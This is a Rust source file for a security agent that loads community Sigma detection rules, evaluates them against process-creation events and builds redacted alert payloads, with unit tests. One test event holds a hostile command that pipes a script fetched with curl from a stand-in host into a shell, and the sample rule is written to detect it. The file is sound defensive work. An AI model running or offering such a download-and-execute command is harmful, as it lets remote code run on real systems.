//! Zero-dependency pure-Rust Sigma YAML rule loader and evaluator for `process_creation`.
//!
//! Loads standard community Sigma `.yml`/`.yaml` files (single file or directory) via
//! `--sigma-rules` / `SOAR_SIGMA_RULES` and evaluates them alongside built-in process-chain rules.

use crate::process_chain::ProcessCreateEvent;
use anyhow::Result;
use serde_json::{json, Value};
use std::collections::{BTreeMap, BTreeSet};
use std::path::{Path, PathBuf};
use std::sync::{OnceLock, RwLock};

static GLOBAL_SIGMA_RULES: OnceLock<RwLock<Vec<SigmaRule>>> = OnceLock::new();

fn sigma_store() -> &'static RwLock<Vec<SigmaRule>> {
    GLOBAL_SIGMA_RULES.get_or_init(|| RwLock::new(Vec::new()))
}

pub(crate) fn init_global_sigma_rules(path: &str) -> Result<usize> {
    let trimmed = path.trim();
    if trimmed.is_empty() {
        return Ok(0);
    }
    let rules = load_sigma_rules(Path::new(trimmed))?;
    let count = rules.len();
    if let Ok(mut guard) = sigma_store().write() {
        *guard = rules;
    }
    Ok(count)
}

pub(crate) fn evaluate_global_sigma(ev: &ProcessCreateEvent) -> Option<SigmaRuleMatch> {
    let rules = sigma_store().read().ok()?;
    evaluate_sigma_rules(ev, &rules)
}

#[derive(Debug, Clone, PartialEq, Eq)]
pub(crate) enum MatchOp {
    Exact,
    Contains,
    ContainsAll,
    EndsWith,
    StartsWith,
}

#[derive(Debug, Clone, PartialEq, Eq)]
pub(crate) struct FieldMatcher {
    pub field: String,
    pub op: MatchOp,
    pub values: Vec<String>,
}

#[derive(Debug, Clone, PartialEq, Eq)]
pub(crate) struct SigmaRule {
    pub id: String,
    pub title: String,
    pub level: u8,
    pub severity: String,
    pub tags: Vec<String>,
    pub selections: BTreeMap<String, Vec<FieldMatcher>>,
    pub condition: String,
}

#[derive(Debug, Clone, PartialEq, Eq)]
pub(crate) struct SigmaRuleMatch {
    pub rule_id: String,
    pub sigma_id: String,
    pub title: String,
    pub level: u8,
    pub description: String,
    pub groups: Vec<String>,
}

fn level_str_to_num(level: &str) -> (u8, String) {
    match level.trim().to_ascii_lowercase().as_str() {
        "critical" => (12, "critical".to_string()),
        "high" => (10, "high".to_string()),
        "medium" => (8, "medium".to_string()),
        "low" => (5, "low".to_string()),
        "informational" | "info" => (3, "info".to_string()),
        _ => (8, "medium".to_string()),
    }
}

fn unquote_yaml(raw: &str) -> String {
    let s = raw.trim();
    if s.len() >= 2
        && ((s.starts_with('\'') && s.ends_with('\'')) || (s.starts_with('"') && s.ends_with('"')))
    {
        let inner = &s[1..s.len() - 1];
        if s.starts_with('"') {
            return inner
                .replace("\\\\", "\\")
                .replace("\\\"", "\"")
                .replace("\\n", "\n")
                .replace("\\t", "\t");
        }
        return inner.replace("''", "'");
    }
    s.to_string()
}

fn strip_yaml_comment(line: &str) -> &str {
    let mut in_single = false;
    let mut in_double = false;
    let mut prev_ws = true;
    let bytes = line.as_bytes();
    for (i, &b) in bytes.iter().enumerate() {
        match b {
            b'\'' if !in_double => in_single = !in_single,
            b'"' if !in_single && (i == 0 || bytes[i - 1] != b'\\') => in_double = !in_double,
            b'#' if !in_single && !in_double && prev_ws => return &line[..i],
            _ => {}
        }
        prev_ws = b.is_ascii_whitespace();
    }
    line
}

fn parse_field_key(raw_key: &str) -> (String, MatchOp) {
    let mut parts = raw_key.trim().split('|');
    let field = parts.next().unwrap_or("").trim().to_ascii_lowercase();
    let mods: Vec<String> = parts.map(|p| p.trim().to_ascii_lowercase()).collect();
    let has_all = mods.iter().any(|m| m == "all");
    let op = if mods.iter().any(|m| m == "endswith") {
        MatchOp::EndsWith
    } else if mods.iter().any(|m| m == "startswith") {
        MatchOp::StartsWith
    } else if mods.iter().any(|m| m == "contains") {
        if has_all {
            MatchOp::ContainsAll
        } else {
            MatchOp::Contains
        }
    } else {
        MatchOp::Exact
    };
    (field, op)
}

/// Parse one or more Sigma YAML documents (`---` separated) targeting `process_creation`.
pub(crate) fn parse_sigma_yaml(src: &str) -> Result<Vec<SigmaRule>> {
    let mut out = Vec::new();
    for doc in src.split("\n---") {
        if let Some(rule) = parse_single_sigma_doc(doc)? {
            out.push(rule);
        }
    }
    Ok(out)
}

fn parse_single_sigma_doc(doc: &str) -> Result<Option<SigmaRule>> {
    let mut title = String::new();
    let mut id = String::new();
    let mut level_raw = "medium".to_string();
    let mut category = String::new();
    let mut tags: Vec<String> = Vec::new();
    let mut selections: BTreeMap<String, Vec<FieldMatcher>> = BTreeMap::new();
    let mut condition = String::new();

    #[derive(PartialEq, Eq)]
    enum TopSection {
        None,
        LogSource,
        Tags,
        Detection,
    }

    let mut section = TopSection::None;
    let mut cur_sel: Option<String> = None;
    let mut cur_sel_indent: usize = 0;
    let mut cur_field_idx: Option<usize> = None;

    for raw_line in doc.lines() {
        let cleaned = strip_yaml_comment(raw_line).trim_end();
        let trimmed = cleaned.trim();
        if trimmed.is_empty() || trimmed == "---" || trimmed == "..." {
            continue;
        }
        let indent = cleaned.len() - cleaned.trim_start().len();

        if indent == 0 {
            cur_sel = None;
            cur_field_idx = None;
            if let Some((k, v)) = trimmed.split_once(':') {
                let key = k.trim();
                let val = unquote_yaml(v);
                match key {
                    "title" => {
                        title = val;
                        section = TopSection::None;
                    }
                    "id" => {
                        id = val;
                        section = TopSection::None;
                    }
                    "level" => {
                        level_raw = val;
                        section = TopSection::None;
                    }
                    "logsource" => section = TopSection::LogSource,
                    "tags" => section = TopSection::Tags,
                    "detection" => section = TopSection::Detection,
                    _ => section = TopSection::None,
                }
            }
            continue;
        }

        match section {
            TopSection::LogSource => {
                if let Some((k, v)) = trimmed.split_once(':') {
                    if k.trim() == "category" {
                        category = unquote_yaml(v).to_ascii_lowercase();
                    }
                }
            }
            TopSection::Tags => {
                if let Some(rest) = trimmed.strip_prefix('-') {
                    let tag = unquote_yaml(rest);
                    if !tag.is_empty() {
                        tags.push(tag);
                    }
                }
            }
            TopSection::Detection => {
                // Detection block children: `condition:` or `<selection_name>:`
                if cur_sel.is_none() || indent <= cur_sel_indent {
                    cur_field_idx = None;
                    if let Some((k, v)) = trimmed.split_once(':') {
                        let key = k.trim();
                        let val = v.trim();
                        if key == "condition" {
                            condition = unquote_yaml(val);
                            cur_sel = None;
                        } else {
                            cur_sel = Some(key.to_string());
                            cur_sel_indent = indent;
                            selections.entry(key.to_string()).or_default();
                        }
                    }
                    continue;
                }

                // Inside a selection block
                if let Some(sel_name) = cur_sel.as_ref() {
                    if let Some(rest) = trimmed.strip_prefix('-') {
                        let item_str = rest.trim();
                        // Handle `- Field|mod: value` inline list-of-maps or `- value`
                        if let Some((fk, fv)) = item_str.split_once(':') {
                            if !fk.starts_with('\'') && !fk.starts_with('"') && !fk.contains(' ') {
                                let (field, op) = parse_field_key(fk);
                                let val = unquote_yaml(fv);
                                let list = selections.entry(sel_name.clone()).or_default();
                                let values = if val.is_empty() { Vec::new() } else { vec![val] };
                                list.push(FieldMatcher { field, op, values });
                                cur_field_idx = Some(list.len() - 1);
                                continue;
                            }
                        }
                        if let Some(idx) = cur_field_idx {
                            if let Some(list) = selections.get_mut(sel_name) {
                                if let Some(fm) = list.get_mut(idx) {
                                    let val = unquote_yaml(item_str);
                                    if !val.is_empty() {
                                        fm.values.push(val);
                                    }
                                }
                            }
                        }
                    } else if let Some((fk, fv)) = trimmed.split_once(':') {
                        let (field, op) = parse_field_key(fk);
                        let raw_val = fv.trim();
                        let values = if raw_val.is_empty() {
                            Vec::new()
                        } else if raw_val.starts_with('[') && raw_val.ends_with(']') {
                            raw_val[1..raw_val.len() - 1]
                                .split(',')
                                .map(unquote_yaml)
                                .filter(|s| !s.is_empty())
                                .collect()
                        } else {
                            vec![unquote_yaml(raw_val)]
                        };
                        let list = selections.entry(sel_name.clone()).or_default();
                        list.push(FieldMatcher { field, op, values });
                        cur_field_idx = Some(list.len() - 1);
                    }
                }
            }
            TopSection::None => {}
        }
    }

    if title.is_empty() || selections.is_empty() {
        return Ok(None);
    }
    // Only evaluate process_creation (or unspecified logsource) Sigma rules against ProcessCreateEvent.
    if !category.is_empty() && category != "process_creation" {
        return Ok(None);
    }
    if condition.is_empty() {
        if let Some(first_key) = selections.keys().next() {
            condition = first_key.clone();
        }
    }
    if id.is_empty() {
        id = title
            .to_ascii_lowercase()
            .chars()
            .map(|c| if c.is_ascii_alphanumeric() { c } else { '_' })
            .collect();
    }
    let (level, severity) = level_str_to_num(&level_raw);
    Ok(Some(SigmaRule {
        id,
        title,
        level,
        severity,
        tags,
        selections,
        condition,
    }))
}

pub(crate) fn load_sigma_rules(path: &Path) -> Result<Vec<SigmaRule>> {
    let mut files: Vec<PathBuf> = Vec::new();
    if path.is_dir() {
        collect_sigma_files(path, 0, &mut files)?;
        files.sort();
    } else {
        files.push(path.to_path_buf());
    }
    let mut rules = Vec::new();
    for f in files {
        let src = std::fs::read_to_string(&f)?;
        rules.extend(parse_sigma_yaml(&src)?);
    }
    Ok(rules)
}

const MAX_SIGMA_DIR_DEPTH: usize = 8;

fn collect_sigma_files(dir: &Path, depth: usize, out: &mut Vec<PathBuf>) -> Result<()> {
    if depth > MAX_SIGMA_DIR_DEPTH {
        return Ok(());
    }
    for entry in std::fs::read_dir(dir)? {
        let entry = entry?;
        let p = entry.path();
        let Ok(meta) = std::fs::symlink_metadata(&p) else {
            continue;
        };
        if meta.file_type().is_symlink() {
            continue;
        }
        if meta.is_dir() {
            collect_sigma_files(&p, depth + 1, out)?;
        } else if meta.is_file() {
            if let Some(ext) = p.extension().and_then(|e| e.to_str()) {
                if ext.eq_ignore_ascii_case("yml") || ext.eq_ignore_ascii_case("yaml") {
                    out.push(p);
                }
            }
        }
    }
    Ok(())
}

fn field_value<'a>(ev: &'a ProcessCreateEvent, field: &str) -> &'a str {
    match field {
        "image" => &ev.image,
        "commandline" | "command_line" => &ev.command_line,
        "parentimage" | "parent_image" => &ev.parent_image,
        "parentcommandline" | "parent_command_line" => &ev.parent_command_line,
        "user" => &ev.user,
        "hashes" => &ev.hashes,
        _ => "",
    }
}

fn matches_field(ev: &ProcessCreateEvent, fm: &FieldMatcher) -> bool {
    if fm.values.is_empty() {
        return false;
    }
    let val = field_value(ev, &fm.field).to_ascii_lowercase();
    if val.is_empty() {
        return false;
    }
    match fm.op {
        MatchOp::Exact => fm
            .values
            .iter()
            .any(|v| val == v.to_ascii_lowercase()),
        MatchOp::Contains => fm
            .values
            .iter()
            .any(|v| val.contains(&v.to_ascii_lowercase())),
        MatchOp::ContainsAll => fm
            .values
            .iter()
            .all(|v| val.contains(&v.to_ascii_lowercase())),
        MatchOp::EndsWith => fm.values.iter().any(|v| {
            let needle = v.to_ascii_lowercase();
            val.ends_with(&needle) || val.replace('\\', "/").ends_with(&needle.replace('\\', "/"))
        }),
        MatchOp::StartsWith => fm.values.iter().any(|v| {
            let needle = v.to_ascii_lowercase();
            val.starts_with(&needle)
                || val.replace('\\', "/").starts_with(&needle.replace('\\', "/"))
        }),
    }
}

fn eval_selection(ev: &ProcessCreateEvent, matchers: &[FieldMatcher]) -> bool {
    !matchers.is_empty() && matchers.iter().all(|m| matches_field(ev, m))
}

#[derive(Debug, Clone, Copy, PartialEq, Eq)]
enum WildcardQuantifier {
    All,
    AtLeast(usize),
}

fn eval_wildcard(
    results: &BTreeMap<String, bool>,
    pattern: &str,
    quantifier: WildcardQuantifier,
) -> bool {
    let matched: Vec<bool> = if let Some(prefix) = pattern.strip_suffix('*') {
        results
            .iter()
            .filter(|(k, _)| k.starts_with(prefix))
            .map(|(_, &v)| v)
            .collect()
    } else if pattern.eq_ignore_ascii_case("them") {
        results.values().copied().collect()
    } else {
        results.get(pattern).copied().into_iter().collect()
    };
    if matched.is_empty() {
        return false;
    }
    match quantifier {
        WildcardQuantifier::All => matched.into_iter().all(|v| v),
        WildcardQuantifier::AtLeast(n) => matched.into_iter().filter(|&v| v).count() >= n,
    }
}

#[derive(Debug, Clone, PartialEq, Eq)]
enum CondToken {
    LParen,
    RParen,
    And,
    Or,
    Not,
    Of,
    Ident(String),
}

fn tokenize_condition(condition: &str) -> Vec<CondToken> {
    let mut tokens = Vec::new();
    let mut chars = condition.chars().peekable();
    while let Some(&c) = chars.peek() {
        if c.is_whitespace() {
            chars.next();
            continue;
        }
        match c {
            '(' => {
                chars.next();
                tokens.push(CondToken::LParen);
            }
            ')' => {
                chars.next();
                tokens.push(CondToken::RParen);
            }
            _ => {
                let mut word = String::new();
                while let Some(&ch) = chars.peek() {
                    if ch.is_whitespace() || ch == '(' || ch == ')' {
                        break;
                    }
                    word.push(ch);
                    chars.next();
                }
                match word.to_ascii_lowercase().as_str() {
                    "and" => tokens.push(CondToken::And),
                    "or" => tokens.push(CondToken::Or),
                    "not" => tokens.push(CondToken::Not),
                    "of" => tokens.push(CondToken::Of),
                    _ => tokens.push(CondToken::Ident(word)),
                }
            }
        }
    }
    tokens
}

const MAX_COND_DEPTH: usize = 64;

struct CondParser<'a> {
    tokens: Vec<CondToken>,
    pos: usize,
    results: &'a BTreeMap<String, bool>,
}

impl<'a> CondParser<'a> {
    fn peek(&self) -> Option<&CondToken> {
        self.tokens.get(self.pos)
    }

    fn next(&mut self) -> Option<CondToken> {
        if self.pos < self.tokens.len() {
            let tok = self.tokens[self.pos].clone();
            self.pos += 1;
            Some(tok)
        } else {
            None
        }
    }

    fn parse_or(&mut self, depth: usize) -> Option<bool> {
        if depth > MAX_COND_DEPTH {
            return None;
        }
        let mut lhs = self.parse_and(depth + 1)?;
        while matches!(self.peek(), Some(CondToken::Or)) {
            self.next();
            let rhs = self.parse_and(depth + 1)?;
            lhs = lhs || rhs;
        }
        Some(lhs)
    }

    fn parse_and(&mut self, depth: usize) -> Option<bool> {
        if depth > MAX_COND_DEPTH {
            return None;
        }
        let mut lhs = self.parse_unary(depth + 1)?;
        while matches!(self.peek(), Some(CondToken::And)) {
            self.next();
            let rhs = self.parse_unary(depth + 1)?;
            lhs = lhs && rhs;
        }
        Some(lhs)
    }

    fn parse_unary(&mut self, depth: usize) -> Option<bool> {
        if depth > MAX_COND_DEPTH {
            return None;
        }
        if matches!(self.peek(), Some(CondToken::Not)) {
            self.next();
            let val = self.parse_unary(depth + 1)?;
            return Some(!val);
        }
        self.parse_primary(depth + 1)
    }

    fn parse_primary(&mut self, depth: usize) -> Option<bool> {
        if depth > MAX_COND_DEPTH {
            return None;
        }
        match self.next()? {
            CondToken::LParen => {
                let inner = self.parse_or(depth + 1)?;
                match self.next() {
                    Some(CondToken::RParen) => Some(inner),
                    _ => None,
                }
            }
            CondToken::Ident(word) => {
                if matches!(self.peek(), Some(CondToken::Of)) {
                    self.next();
                    let pat = match self.next()? {
                        CondToken::Ident(p) => p,
                        _ => return None,
                    };
                    let low = word.to_ascii_lowercase();
                    let quantifier = if low == "all" {
                        WildcardQuantifier::All
                    } else if low == "any" {
                        WildcardQuantifier::AtLeast(1)
                    } else if let Ok(n) = low.parse::<usize>() {
                        if n == 0 {
                            return None;
                        }
                        WildcardQuantifier::AtLeast(n)
                    } else {
                        return None;
                    };
                    Some(eval_wildcard(self.results, &pat, quantifier))
                } else {
                    Some(self.results.get(&word).copied().unwrap_or(false))
                }
            }
            _ => None,
        }
    }
}

fn eval_condition(condition: &str, results: &BTreeMap<String, bool>) -> bool {
    let tokens = tokenize_condition(condition);
    if tokens.is_empty() {
        return false;
    }
    let mut parser = CondParser {
        tokens,
        pos: 0,
        results,
    };
    match parser.parse_or(0) {
        Some(val) if parser.pos == parser.tokens.len() => val,
        _ => false,
    }
}

fn sigma_groups(rule: &SigmaRule) -> Vec<String> {
    let mut groups: BTreeSet<String> = BTreeSet::new();
    groups.insert("process_chain".to_string());
    groups.insert("sigma".to_string());
    for tag in &rule.tags {
        let low = tag.trim().to_ascii_lowercase();
        if let Some(rest) = low.strip_prefix("attack.t") {
            groups.insert(format!("attack_T{}", rest.to_ascii_uppercase()));
        } else if let Some(tactic) = low.strip_prefix("attack.") {
            groups.insert(format!("attack_{}", tactic));
        }
    }
    groups.into_iter().collect()
}

pub(crate) fn evaluate_sigma_rules(
    ev: &ProcessCreateEvent,
    rules: &[SigmaRule],
) -> Option<SigmaRuleMatch> {
    let mut best: Option<SigmaRuleMatch> = None;
    for rule in rules {
        let mut results: BTreeMap<String, bool> = BTreeMap::new();
        for (name, matchers) in &rule.selections {
            results.insert(name.clone(), eval_selection(ev, matchers));
        }
        if eval_condition(&rule.condition, &results) {
            let candidate = SigmaRuleMatch {
                rule_id: "110100".to_string(),
                sigma_id: rule.id.clone(),
                title: rule.title.clone(),
                level: rule.level,
                description: format!("SOAR Sigma: {}", rule.title),
                groups: sigma_groups(rule),
            };
            if best.as_ref().map(|b| candidate.level > b.level).unwrap_or(true) {
                best = Some(candidate);
            }
        }
    }
    best
}

pub(crate) fn build_sigma_payload(
    agent_id: &str,
    agent_name: &str,
    ev: &ProcessCreateEvent,
    m: &SigmaRuleMatch,
) -> Value {
    let ts = if ev.system_time.is_empty() {
        chrono::Utc::now().to_rfc3339()
    } else {
        ev.system_time.clone()
    };
    let safe_cmd = crate::process_chain::redact_secrets(&ev.command_line);
    let safe_parent_cmd = crate::process_chain::redact_secrets(&ev.parent_command_line);
    json!({
        "rule": {
            "id": m.rule_id,
            "level": m.level,
            "description": m.description,
            "groups": m.groups,
            "sigma_id": m.sigma_id,
        },
        "agent": {
            "id": agent_id,
            "name": agent_name,
        },
        "timestamp": ts,
        "location": "soar-agent-sigma",
        "data": {
            "win": {
                "eventdata": {
                    "image": ev.image,
                    "commandLine": safe_cmd,
                    "parentImage": ev.parent_image,
                    "parentCommandLine": safe_parent_cmd,
                    "user": ev.user,
                    "processId": ev.process_id,
                    "parentProcessId": ev.parent_process_id,
                    "hashes": ev.hashes,
                }
            }
        }
    })
}

#[cfg(test)]
mod tests {
    use super::*;

    const SAMPLE_SIGMA: &str = r#"
title: Suspicious Curl Pipe to Bash
id: 9f0b3c12-1111-4444-8888-abcdef123456
level: high
logsource:
    category: process_creation
    product: linux
tags:
    - attack.execution
    - attack.t1059.004
detection:
    selection_img:
        Image|endswith:
            - '/bash'
            - '/sh'
    selection_cmd:
        CommandLine|contains|all:
            - 'curl'
            - 'http'
    filter_health:
        CommandLine|contains: '127.0.0.1/healthz'
    condition: selection_img and selection_cmd and not filter_health
"#;

    #[test]
    fn parses_and_evaluates_sigma_process_creation_rule() {
        let rules = parse_sigma_yaml(SAMPLE_SIGMA).unwrap();
        assert_eq!(rules.len(), 1);
        assert_eq!(rules[0].level, 10);

        let evil = ProcessCreateEvent {
            image: "/usr/bin/bash".to_string(),
            command_line: "bash -c 'curl -sSL http://evil.test/p.sh | sh'".to_string(),
            ..Default::default()
        };
        let m = evaluate_sigma_rules(&evil, &rules).expect("should match sigma rule");
        assert_eq!(m.rule_id, "110100");
        assert_eq!(m.level, 10);
        assert!(m.groups.contains(&"sigma".to_string()));
        assert!(m.groups.contains(&"attack_T1059.004".to_string()));

        // Filter must suppress benign healthcheck
        let filtered = ProcessCreateEvent {
            image: "/usr/bin/bash".to_string(),
            command_line: "bash -c 'curl http://127.0.0.1/healthz'".to_string(),
            ..Default::default()
        };
        assert_eq!(evaluate_sigma_rules(&filtered, &rules), None);
    }

    #[test]
    fn loads_sigma_rules_from_directory_and_skips_non_process_categories() {
        let dir = Path::new(env!("CARGO_MANIFEST_DIR")).join("target/soar-test-sigma");
        let _ = std::fs::remove_dir_all(&dir);
        std::fs::create_dir_all(&dir).unwrap();
        std::fs::write(dir.join("01-proc.yml"), SAMPLE_SIGMA).unwrap();
        std::fs::write(
            dir.join("02-dns.yml"),
            "title: DNS Query\nlogsource:\n  category: dns_query\ndetection:\n  selection:\n    query: evil.test\n  condition: selection\n",
        )
        .unwrap();

        let rules = load_sigma_rules(&dir).unwrap();
        assert_eq!(rules.len(), 1);
        assert_eq!(rules[0].title, "Suspicious Curl Pipe to Bash");

        let _ = std::fs::remove_dir_all(&dir);
    }

    #[test]
    fn eval_condition_handles_parens_precedence_whitespace_and_quantifiers() {
        let mut res = BTreeMap::new();
        res.insert("selection".to_string(), true);
        res.insert("a".to_string(), false);
        res.insert("b".to_string(), true);
        res.insert("c".to_string(), true);
        res.insert("d".to_string(), false);
        res.insert("filter".to_string(), true);

        // `selection and not (a or b)` must be FALSE when b=true (broken flat splitter returned TRUE)
        assert!(!eval_condition("selection and not (a or b)", &res));
        res.insert("b".to_string(), false);
        assert!(eval_condition("selection and not (a or b)", &res));

        // Double / arbitrary whitespace must not bypass `not` or `and`
        assert!(!eval_condition("selection  and  not  filter", &res));
        res.insert("filter".to_string(), false);
        assert!(eval_condition("selection  and  not  filter", &res));
        assert!(eval_condition("selection\tand\tnot\tfilter", &res));

        // Nested parentheses: ((a or b) and not (c and d))
        res.insert("a".to_string(), true);
        assert!(eval_condition("((a or b) and not (c and d))", &res));
        res.insert("d".to_string(), true);
        assert!(!eval_condition("((a or b) and not (c and d))", &res));

        // Wildcard quantifiers combined with parens & negation
        let mut qres = BTreeMap::new();
        qres.insert("sel_1".to_string(), true);
        qres.insert("sel_2".to_string(), false);
        qres.insert("flt_1".to_string(), false);
        qres.insert("flt_2".to_string(), true);
        assert!(!eval_condition("1 of sel_* and not (1 of flt_*)", &qres));
        assert!(eval_condition("1 of sel_* and not (all of flt_*)", &qres));
        assert!(!eval_condition("all of them", &qres));

        // Malformed expressions fail closed
        assert!(!eval_condition("", &res));
        assert!(!eval_condition("(selection and a", &res));
        assert!(!eval_condition("selection and )", &res));
    }

    #[test]
    fn build_sigma_payload_redacts_secrets_in_command_lines() {
        let ev = ProcessCreateEvent {
            image: "/usr/bin/curl".to_string(),
            command_line: "curl -H 'Authorization: Bearer supersecret_tok_999' --token=abc12345 https://example.test".to_string(),
            parent_image: "/usr/bin/bash".to_string(),
            parent_command_line: "bash -c API_KEY=my_secret_key_xyz ./run.sh".to_string(),
            user: "appuser".to_string(),
            process_id: "4242".to_string(),
            parent_process_id: "4200".to_string(),
            ..Default::default()
        };
        let m = SigmaRuleMatch {
            rule_id: "110100".to_string(),
            sigma_id: "test-sigma-secret".to_string(),
            title: "Test Secret Redaction".to_string(),
            level: 10,
            description: "SOAR Sigma: Test Secret Redaction".to_string(),
            groups: vec!["process_chain".to_string(), "sigma".to_string()],
        };
        let payload = build_sigma_payload("003", "host-1", &ev, &m);
        let cmd = payload["data"]["win"]["eventdata"]["commandLine"]
            .as_str()
            .unwrap();
        let pcmd = payload["data"]["win"]["eventdata"]["parentCommandLine"]
            .as_str()
            .unwrap();
        assert!(!cmd.contains("supersecret_tok_999"), "bearer secret leaked: {cmd}");
        assert!(!cmd.contains("abc12345"), "token secret leaked: {cmd}");
        assert!(!pcmd.contains("my_secret_key_xyz"), "parent secret leaked: {pcmd}");
    }
}
